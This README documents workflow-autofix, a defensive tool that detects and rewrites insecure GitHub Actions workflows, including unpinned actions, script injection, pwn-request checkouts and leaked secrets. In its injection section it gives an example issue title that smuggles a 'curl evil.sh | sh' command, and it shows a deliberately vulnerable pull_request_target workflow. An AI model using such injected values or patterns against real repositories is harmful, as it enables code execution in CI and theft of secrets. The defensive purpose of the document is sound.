# workflow-autofix

**Finds *and* fixes common GitHub Actions security problems (and can look further back at old branches, history and whole orgs): unpinned actions, script injection, and checkout credentials left on disk. Also flags "pwn request" workflows that run a pull request's code with secrets, and workflows that run unpinned (branch) code with secrets in scope.** Use it as a **GitHub Action**, a **pre-commit hook**, or a **CLI**. Standard library only, no dependencies.

**Used by:** [cnpm/cnpmcore](https://github.com/cnpm/cnpmcore) ([cnpm/cnpmcore#1227](https://github.com/cnpm/cnpmcore/pull/1227), merged Dec 8, 2026)

**The GitHub Action never changes your files or your CI.** It accepts only `check` and `diff`: it never writes files, commits, pushes or opens pull requests. `fix` exists only in the local CLI and the opt-in `workflow-autofix-fix` pre-commit hook, which you run yourself.

Report-only scanners tell you what's wrong. workflow-autofix also writes the exact fix, and leaves anything it can't fix safely for you to review.

## Quick start (GitHub Action)

Copy this into `.github/workflows/workflow-autofix.yml`:

```yaml
name: workflow-autofix
on: [push, pull_request]

permissions:
  contents: read

jobs:
  workflow-autofix:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
        with:
          persist-credentials: false
      - uses: fitzyracing1/workflow-autofix@v0.1.0
```

To pin this action to a commit SHA, use this line instead:

```yaml
      - uses: fitzyracing1/workflow-autofix@6758d7b1b36c1d39e8bbb98ac8e253fb427cc786 # v0.1.0
```

With the defaults the step reports findings as annotations and fails if there are any. Set `fail-on: never` to report without failing. Nothing in your repository or workflows is modified.

## Install and use

### 1. GitHub Action: options

Start from the [quick start](#quick-start-github-action) above. To show the suggested patch in the job summary (nothing is written), pick checks, or report without failing:

```yaml
      - uses: fitzyracing1/workflow-autofix@v0.1.0
        with:
          mode: diff                          # check (default) | diff
          path: .github/workflows
          checks: pin,injection,credentials,pwn-request,floating-ref   # any comma list (default: all five)
          fail-on: never                      # findings (default) | never
          sponsor-note: true                  # one quiet line at the end of the job summary
```

| Input | Default | What it does |
|---|---|---|
| `mode` | `check` | `check` reports findings as annotations. `diff` also shows the suggested patch in the job summary. `fix` is rejected with an error: the action never changes your files. |
| `path` | `.github/workflows` | Repo root, a workflows directory, or one workflow file |
| `checks` | `pin,injection,credentials,pwn-request,floating-ref` | Which checks to run. Workflows that already set `checks:` explicitly (for example `pin,injection,credentials`) keep exactly that set; only the default gained `pwn-request` and `floating-ref`. |
| `fail-on` | `findings` | `findings` fails the step when there are findings. `never` only reports (annotations become warnings). |
| `sponsor-note` | `true` | Adds one quiet sponsor line at the end of the job summary. It never appears in annotations or CLI output and never affects the result. |

| Output | What it is |
|---|---|
| `findings` | Number of findings |
| `fixable` | Findings with an automatic fix (`diff` mode; `check` mode never resolves SHAs, so it's 0 there) |
| `result` | `pass` or `findings` |

In `diff` mode the action resolves tags to commit SHAs with the job's read-only `github.token`.

### 2. pre-commit

```yaml
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/fitzyracing1/workflow-autofix
    rev: v0.1.0
    hooks:
      - id: workflow-autofix        # check; fails on findings
      # - id: workflow-autofix-fix  # opt-in: applies the safe fixes to your local files
```

```sh
pre-commit install
```

The fix hook changes your local files and then fails, so you review the change with `git diff` before committing.

### 3. CLI (pipx, no clone)

```sh
pipx run --spec git+https://github.com/fitzyracing1/workflow-autofix@v0.1.0 workflow-autofix check
pipx run --spec git+https://github.com/fitzyracing1/workflow-autofix@v0.1.0 workflow-autofix diff
pipx run --spec git+https://github.com/fitzyracing1/workflow-autofix@v0.1.0 workflow-autofix fix --checks pin,credentials
```

| Command | What it does |
|---|---|
| `check` | Report findings. Exit 1 on findings. Offline by default: never calls the network (only the API fallback of `--branches` and `--org` / `--repos-file` do). `--json`, `--github` (annotations), `--warn-only`. |
| `diff` | Print the safe fixes as a unified diff. Writes nothing. Findings it won't fix are listed on stderr with the reason. |
| `fix` | Write those fixes to local files. Review with `git diff`. |
| `--checks` | Comma list of `pin`, `injection`, `credentials`, `pwn-request`, `floating-ref` (default: all). `pwn-request` and `floating-ref` are report-only. |
| `--branches` / `--branch-glob`, `--history`, `--org` / `--repos-file` | Look further back: other branches, past commits, whole orgs. See [Looking further back](#looking-further-back-branches-history-and-whole-orgs). All read-only. |
| `--offline` / `--sha-map FILE` | Don't call the GitHub API; optionally resolve tags from a JSON map `{"owner/repo@tag": "<sha>"}` |

The CLI and hooks never commit, push or open pull requests. SHA lookups use `gh api` when `gh` is installed (your login, better rate limits) and fall back to unauthenticated HTTPS.

## Looking further back: branches, history and whole orgs

Three opt-in scans look beyond the current checkout. All of them are **read-only and report-only**: nothing is rewritten, no other branch is touched, and no secret value is ever printed.

### Branch scan: old release branches keep their old holes

A workflow can be fixed on the default branch and still be live on `release/1.x`. The branch scan reads `.github/workflows` on other branches and reports each finding **with its branch**. Findings that are **fixed on the default branch but still present on another branch** are flagged (including workflows that were deleted from the default branch).

Which copy of a workflow runs depends on the trigger, and the flag says so:

- `push`, `pull_request` and `pull_request_target` (and the review events) use the workflow file of the branch they run on, or **of the branch the PR targets**. An old release branch is still exposed when people push to it or open PRs against it.
- `workflow_run`, `issue_comment`, `schedule` and the other default-branch-only events only ever run the **default branch's** copy. A copy on another branch is reported as dormant until it is merged or backported into the default branch, which is exactly how an old hole comes back.

```sh
workflow-autofix check --branches                              # release branches (default selector)
workflow-autofix check --branch-glob 'release/*,v*.x,hotfix/*' # your own globs (implies --branches)
workflow-autofix check --branch-glob 'release,protected,recent:30,!release/old-*'
```

| Selector | Matches |
|---|---|
| `release` | `release`, `release/*`, `releases/*`, `release-*`, `v1.x` / `v12` / `1.x` / `1.4` style version branches, `maint/*`, `maintenance/*`, `lts` / `lts/*`, `stable` / `stable/*`, `hotfix/*`, `support/*` (default) |
| `protected` | branches with branch protection (needs the GitHub API) |
| `recent[:DAYS]` | branches whose tip commit is at most DAYS old (default 90) |
| `all` | every branch except the default |
| any glob | for example `deploy/*`; `!glob` excludes |

- Branch data comes from **local git refs** (remote-tracking refs first), and the **GitHub API** is only a fallback: when the checkout shows no other branches (single-branch or shallow clone), or for `protected`. `--repo OWNER/REPO` names the repository (default: `origin` or `GITHUB_REPOSITORY`); `--offline` never uses the API. The default branch comes from `origin/HEAD`, the event payload, `main` / `master` or `--default-branch`.
- **In CI use `fetch-depth: 0` on `actions/checkout`**, otherwise the other branches are not in the checkout (the scan then falls back to the API, or tells you so).
- `--max-branches N` (default 50) keeps the most recently updated matches. The checked-out branch and the default branch are skipped (the normal scan covers them). Branches with identical workflows are read once but reported for each branch.
- Branch findings are never auto-fixed (`diff` / `fix` list them as not fixed). Fix them on that branch, or backport the fix. They count like normal findings: `check` exits 1 and the action fails (unless `fail-on: never`). In annotations they carry no file/line, because the file is not in the checkout.

### History scan: what was ever committed

```sh
workflow-autofix check --history                      # last 1000 commits that touched .github/workflows
workflow-autofix check --history --since 2025-01-01   # or --max-commits 200
workflow-autofix check --history --history-all-refs   # secrets on every branch and tag, not just HEAD
```

It walks past commits that touched `.github/workflows` and reports:

- **Secrets that were ever committed**: GitHub tokens (`ghp_` `gho_` `ghu_` `ghs_` `ghr_`, fine-grained `github_pat_`), AWS access key IDs and secret keys, private keys (PEM, including multi-line), Slack tokens and webhooks, Stripe live keys, npm / PyPI / SendGrid / Docker Hub tokens, Google API keys, passwords in URLs, plus a medium-confidence generic `token / secret / password / api_key: <random value>` rule. Every match must pass an **entropy check** and a placeholder filter (`example`, `xxxx`, `changeme`, expressions like `${{ secrets.X }}`, all-same characters; hex digests such as commit SHAs are ignored) to keep false positives down.
- **Past windows** in which a **pwn-request** or **injection** pattern existed, with the opening and closing commit and date, how long it lasted, and whether it is still present (renamed files are followed; the history is HEAD's first-parent line, and a window that began before the scanned range says so).

**Secret values are never printed or stored in a finding.** You get the type, a redacted fingerprint (a short SHA-256 prefix plus the last 4 characters, for example `sha256:3fa9c1d2...wXy4`; private keys show the hash only), the file, the commit and the date, whether it is still in the current tree, and the advice to **revoke / rotate it**: deleting a line does not remove it from history.

History findings are **report-only**: no autofix, they appear as `history-secret` / `history-pattern` findings (JSON `"history": true`), they are always annotated as warnings, and they **never fail the check by default**. Opt in with `--fail-on-history` (action: `fail-on-history: true`). Use `fetch-depth: 0` in CI; a shallow clone is detected and reported. `--max-commits` defaults to 1000 (a notice says when it was reached).

### Multi-repo scan: orgs, users and repo lists (older and less active repos)

```sh
workflow-autofix check --org my-org                              # every repo of an org or user
workflow-autofix check --org my-org --include-inactive           # also the stale ones, marked
workflow-autofix check --repos-file repos.txt --min-pushed-days 180
workflow-autofix check --org my-org --branches --history         # combine all three scans
```

`--org OWNER` (an organization, else a user; repeatable) and `--repos-file FILE` (one `OWNER/REPO` or `https://github.com/OWNER/REPO` per line, `#` comments) list repositories through the GitHub API and read each repo's workflows **without cloning anything**. Set `GH_TOKEN` (or use `gh auth login`) for private repos and a usable rate limit; when GitHub refuses a request the scan stops and says so.

| Flag | What it does |
|---|---|
| (default) | Scans repos pushed to within `--min-pushed-days` (default 365). **Archived and disabled repos are always skipped** (they cannot take a fix), as are forks and empty repos. |
| `--include-inactive` | Also scans repos with no push for `--min-pushed-days`. Their findings are **marked** `[inactive repo: last push YYYY-MM-DD]` and `repo_inactive: true` in JSON. |
| `--min-pushed-days N` | The inactivity threshold. |
| `--include-forks` | Also scans forks. |
| `--max-repos N` | At most N repos, most recently pushed first (default 100). |

It combines with `--branches` (each repo's other branches, through the API) and `--history` (each repo's last 30 commits that touched the workflows, or `--max-commits` / `--since`; secrets and pattern windows are read from the commit patches and the file contents at each commit). Findings carry their repo (`[owner/repo]`, `[owner/repo@branch]`, JSON `"repo"`). The summary lists how many repos were scanned and skipped. Multi-repo mode only reports: `diff` / `fix` with `--org` is rejected, and it scans the current directory only if you also pass a path.

### In the GitHub Action

```yaml
      - uses: actions/checkout@v5
        with:
          fetch-depth: 0                 # needed to see other branches and the history
          persist-credentials: false
      - uses: fitzyracing1/workflow-autofix@v0.1.0   # use the release that has these inputs
        with:
          scan-branches: release         # or: release,protected,recent:60 ; empty = off
          scan-history: true             # report-only unless fail-on-history: true
          history-since: 2025-01-01
          # scan-org: my-org             # multi-repo scan through the API (token: for private repos)
          # include-inactive: true
          # min-pushed-days: 365
```

| Input | Default | What it does |
|---|---|---|
| `scan-branches` | (off) | Branch selector (see above); `true` means `release` |
| `scan-history` | `false` | Run the history scan |
| `history-since` / `history-max-commits` | | Limit the history walk |
| `fail-on-history` | `false` | History findings also fail the step |
| `scan-org` / `scan-repos-file` | | Multi-repo scan (comma list of owners / a repos file); check mode only |
| `include-inactive` / `min-pushed-days` | `false` / `365` | Multi-repo activity filter |
| `token` | `${{ github.token }}` | Token for the API reads (branch fallback, `scan-org`, tag resolution) |

The new output `history-findings` counts history findings; `findings` and `result` cover everything else (including branch and multi-repo findings), so a repo with only history findings still passes. The job summary gets a separate **History** section.

## What each check finds and fixes

### `pin`: actions on a tag or branch instead of a commit

A tag like `@v4` can be moved to different code at any time. Pinning to the full commit SHA makes the workflow run exactly the code you reviewed.

```yaml
# before
      - uses: actions/checkout@v4
# after
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4
```

- Resolves the tag through the GitHub API (annotated tags are followed to their commit) and keeps the tag as a trailing comment, so Dependabot and Renovate keep updating it.
- Covers step actions, sub-path actions (`github/codeql-action/init@v3`) and reusable workflows (`owner/repo/.github/workflows/x.yml@v1`).
- Skips local actions (`./...`), `docker://` images and refs that are already SHAs.
- **Honours `.github/workflows/actions.lock`** (the workflow lockfile written by [`gh actions-lock`](https://gh.io/actions-lockfile)): GitHub Actions resolves the `uses:` references of a covered workflow through the lockfile and runs the exact commit SHAs it records, so a tag the lockfile validly pins is treated as pinned — not flagged, and never rewritten by `diff`/`fix`. Anything the lockfile does not cover keeps the finding: a workflow missing from it, a reference missing from that workflow's entry, or a lock entry without a valid 40-hex commit. A malformed or unknown-version lockfile is ignored with a note, and every finding is reported as if it were absent. The branch and multi-repo scans read each branch's own lockfile the same way.
- **Reported, not rewritten:** branch refs (`@main`, `@master`, a `v3` branch), unknown refs, or when the API can't be reached. Pinning a branch would freeze code that's meant to move, so it's your call.

### `injection`: untrusted input pasted into a `run:` script

`${{ github.event.issue.title }}` is pasted into the script text before the shell runs, so a title like `"; curl evil.sh | sh #` runs as code. Passing it through an environment variable makes the shell treat it as data.

```yaml
# before
      - run: |
          echo "New issue: ${{ github.event.issue.title }}"
          git log -1 origin/${{ github.head_ref }}
# after
      - run: |
          echo "New issue: ${ISSUE_TITLE}"
          git log -1 origin/"${HEAD_REF}"
        env:
          ISSUE_TITLE: ${{ github.event.issue.title }}
          HEAD_REF: ${{ github.head_ref }}
```

- Flags attacker-controllable fields: issue, PR and discussion titles and bodies, comment and review bodies, `github.head_ref`, PR head ref/label, commit messages and author names/emails, `workflow_run` branch and commit fields, wiki page names. Safe values like `github.sha` or `pull_request.number` are ignored.
- It adds to an existing step `env:` (reusing a variable that already holds the same expression) and picks names that don't clash with anything in the file (never `GITHUB_*`, which is reserved).
- The reference it writes is quoted correctly for where the expression sat, and behaves the same as before for ordinary values:

| Where the expression is | Before | After |
|---|---|---|
| unquoted | `echo ${{ github.head_ref }}` | `echo "${HEAD_REF}"` |
| inside `"..."` | `echo "ref: ${{ github.head_ref }}"` | `echo "ref: ${HEAD_REF}"` |
| inside `'...'` | `git push origin HEAD:'${{ github.head_ref }}'` | `git push origin HEAD:"${HEAD_REF}"` |
| inside `'...'` with other text | `echo 'ref: ${{ github.head_ref }} (new)'` | `echo 'ref: '"${HEAD_REF}"' (new)'` (close the quotes, insert a double-quoted reference, reopen) |
| unquoted heredoc (`<<EOF`, `<<-EOF`) | `${{ github.head_ref }}` on a body line | `${HEAD_REF}` |
| `a \|\| b` fallback chain of context values | `"${{ github.head_ref \|\| github.ref_name }}"` | `"${HEAD_REF}"` with `HEAD_REF: ${{ github.head_ref \|\| github.ref_name }}` |

- **Reported, not rewritten:** quoted heredocs (`<<'EOF'`, `<<"EOF"`, `<<\EOF`, where `$VAR` would not expand, so a safe rewrite needs a hand edit), expressions inside backticks, `$(( ))`, `$'...'`, a command substitution inside a heredoc, right after a backslash, or as the whole `run:` value, heredocs the tool can't parse (no terminator), expressions with functions or operators (`toJSON(...)`, `a || 'default'`), a folded (`>`) block scalar, a quoted one-line `run:`, non-bash shells (`pwsh`, `python`, `cmd`), Windows runners, and `runs-on` expressions that could be Windows.
- A bare unquoted expression becomes a quoted one, so the shell no longer word-splits or globs the value. For values that contain spaces that is the point of the fix, but it is a behaviour change you should glance at in `diff`.

### `pwn-request`: running a pull request's code in a privileged workflow (report only)

`pull_request_target` (and `workflow_run`, or `issue_comment` / `pull_request_review*`) workflows run with the base repository's secrets and a token that can write, even when the pull request comes from a fork. If such a workflow also checks out the PR author's code and runs it, any outside contributor can read those secrets and push with that token.

```yaml
# flagged
on: pull_request_target
jobs:
  format:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # the fork's code ...
      - run: npm ci && npm run format                      # ... runs with secrets/write token
```

- Looks for `actions/checkout` whose `ref:` or `repository:` selects PR-controlled code (`github.event.pull_request.head.{sha,ref,repo.*}`, `merge_commit_sha`, `github.head_ref`, `refs/pull/N/{head,merge}`, `github.event.workflow_run.head_{sha,branch,repository}`), and `run:` scripts that do the same with `gh pr checkout` or `git fetch|checkout|merge ... pull/N/head`.
- Reports it when the job then runs something (a later `run:` step, a local `./` action) **or** holds secrets (`secrets.*` other than `GITHUB_TOKEN`, `secrets: inherit`) **or** has an explicit write permission. A checkout whose files are only read, with no secrets and a read-only token, is not reported.
- Not reported: plain `pull_request` workflows (forks get no secrets there), checkouts of the base (`base.sha`, `github.sha`), and jobs filtered to same-repo PRs (`if: github.event.pull_request.head.repo.full_name == github.repository`, or `workflow_run.event == 'push'`). A job using an `environment:` or a label gate is still reported with a note to check the gate.
- A `workflow_run` workflow is only reported when the workflow it follows (`workflows:`) can be started by a pull request. The tool reads the other files in the same directory to find out; if it can't tell, it reports.
- Gates and acknowledgements it notices are listed in the message (`[notes: ...]`), but the finding stays: `author_association` / actor / permission checks in an `if:`, label gates (`types: [labeled]`, `contains(...labels...)`), a job `environment:`, and `allow-unsafe-pr-checkout: true` (which means the risk was acknowledged). Check that each gate really can't be bypassed.
- **No automatic fix.** Safe designs are a design change: check out the base and treat the PR as data, or split into an unprivileged `pull_request` workflow plus a `workflow_run` workflow that only uses its artifacts as data. See GitHub's [Keeping your GitHub Actions and workflows secure: preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/).
- Opt out with `checks: pin,injection,credentials` (action) or `--checks pin,injection,credentials` (CLI).

### `floating-ref`: code that is not pinned even though the workflow is (report only)

Pinning a workflow (or a reusable workflow call) to a commit SHA pins its YAML, not the code it goes on to run. If that workflow checks out *other* code at a branch and runs it with publish secrets, OIDC or write permissions in scope, whoever controls that branch controls your release, and the SHA pin gave a false sense of safety.

```yaml
# flagged: callers pin THIS file to a SHA, but action_ref defaults to a branch
on:
  workflow_call:
    inputs:
      action_ref:
        type: string
        default: master                        # floating-input-default
jobs:
  release:
    permissions: { contents: write, id-token: write }
    steps:
      - uses: actions/checkout@<sha> # v5
        with:
          repository: node-modules/github-actions   # another repository ...
          path: action_repo
          ref: ${{ inputs.action_ref }}              # ... at a branch (floating-checkout-exec)
      - run: node action_repo/scripts/release.js     # ... then run with the token and OIDC
# safe: default: <full commit SHA>, or make the input required and have callers pass a SHA
```

What it reports (each finding has a `high` / `medium` / `low` label at the start of its message):

| Code | What | Severity |
|---|---|---|
| `floating-checkout-exec` | an `actions/checkout` (or another `*checkout*` action) of **another repository** (`repository:` set and not `github.repository`) at a branch (`ref: main`, an input or `a \|\| 'master'` fallback that resolves to one, or no `ref:` = that repo's default branch), and a later step **runs** code from it (`run:` using the checkout's `path:` with an interpreter or as a command, a `working-directory:` inside it, or a local `./` action), in a job that has secrets (`secrets.*` other than `GITHUB_TOKEN`, `secrets: inherit`) or write permissions (including `id-token: write`) | high |
| `floating-checkout` | same, but nothing from the checkout is run by a later step | medium |
| `floating-uses` | `uses:` of an action or reusable workflow at a **branch** (`@master`, `@main`, `@develop`, `@release/x`, `@latest`, ...). Version tags (`@v4`, `@1.2.3`) are left to the `pin` check; this adds the privilege context (also reported by `pin`) | high if the job has secrets / write permissions, otherwise low |
| `floating-input-default` | a `workflow_call` input whose name looks like a ref (`ref`, `branch`, `rev`, `commit`, `sha`, `action_ref`, `toolsRef`, ...) and that is used in the file, with a default that is a branch | high if it feeds a flagged checkout above, otherwise medium |

- A "branch" here is any ref that is not a full commit SHA and not a version tag (`v1`, `1.2.3`, `refs/tags/v1.2.3`). Wildcard versions like `1.x` count as branches.
- Not reported: checkouts of the workflow's own repository (`repository:` absent, `${{ github.repository }}`, or equal to `GITHUB_REPOSITORY` when set), checkouts in jobs with no secrets and no write permission, `ref` inputs with no default or an empty default, defaults that are SHAs, local (`./`) and `docker://` references.
- **No automatic fix:** the right SHA depends on what you reviewed. Resolve it yourself (`git ls-remote <repo> <branch>`) and let Renovate or Dependabot bump it.
- Opt out with `checks: pin,injection,credentials,pwn-request` (action) or `--checks pin,injection,credentials,pwn-request` (CLI).

### `credentials`: `actions/checkout` leaving the token in `.git/config`

By default checkout writes the job's token into `.git/config`, where every later step (and anything uploaded as an artifact) can read it.

```yaml
# before
      - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v5
# after
      - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v5
        with:
          persist-credentials: false
```

- Adds the key to an existing `with:` block (keeping its comments) or creates one.
- **Skipped (not flagged, not changed):** jobs where a later step publishes through git with the persisted token, because turning credentials off would break the release. Detected: `git push`, `git subtree push`, `semantic-release` (and steps named so, or `release`/`publish` scripts), `release-it`, `standard-version`, `lerna publish`, `mike deploy --push`, `mkdocs gh-deploy`, `gh-pages` deploy scripts, and the actions `helm/chart-releaser-action`, `stefanzweifel/git-auto-commit-action`, `EndBug/add-and-commit`, `peaceiris/actions-gh-pages`, `JamesIves/github-pages-deploy-action`, `cycjimmy/semantic-release-action`, `ad-m/github-push-action`, `changesets/action`, `peter-evans/create-pull-request`.
- **Reported, not rewritten:** jobs with softer git use that may or may not need the token (`git commit`, `git fetch`, `git pull`, `git submodule`, `npm version`, local `./` actions it can't see into). Set `persist-credentials: true` explicitly if the job needs it; an explicit value is respected and never reported.

## How fixes stay safe

- Edits are text-based, so comments, quoting and key order are kept. Running `fix` twice changes nothing the second time.
- Anything uncertain is reported with the reason, never rewritten.
- Tested on real workflows from cnpmcore, moveit2, prometheus-operator, adapttable and nightshift: after `fix`, every workflow parses to the same structure apart from the intended changes, and no existing line is removed (`tests/fixtures/regression/`).

## Works alongside harden-permissions and zizmor

workflow-autofix is a sibling of [harden-permissions](https://github.com/fitzyracing1/harden-permissions), which adds least-privilege `permissions:` blocks; run both for full coverage. It also sits happily next to [zizmor](https://github.com/zizmorcore/zizmor) and CodeQL: those audit more rules, and workflow-autofix writes the fix for the problems people hit most.

## Sponsor

workflow-autofix is free and open source, and stays that way. If it saves you time, sponsor it on [GitHub Sponsors](https://github.com/sponsors/fitzyracing1) to keep it maintained:

- [**$5/month Backer**](https://github.com/sponsors/fitzyracing1)
- [**$15/month Insider**](https://github.com/sponsors/fitzyracing1)
- [**$25 one-time**](https://github.com/sponsors/fitzyracing1)
- [**$49/month lit-fixer Pro**](https://github.com/sponsors/fitzyracing1)
- [**$100/month Team**](https://github.com/sponsors/fitzyracing1)
- [**$199/month lit-fixer Team**](https://github.com/sponsors/fitzyracing1)
- [**$400/month Guardrail Partner**](https://github.com/sponsors/fitzyracing1)

## License

MIT © 2026 Joshua Almeida
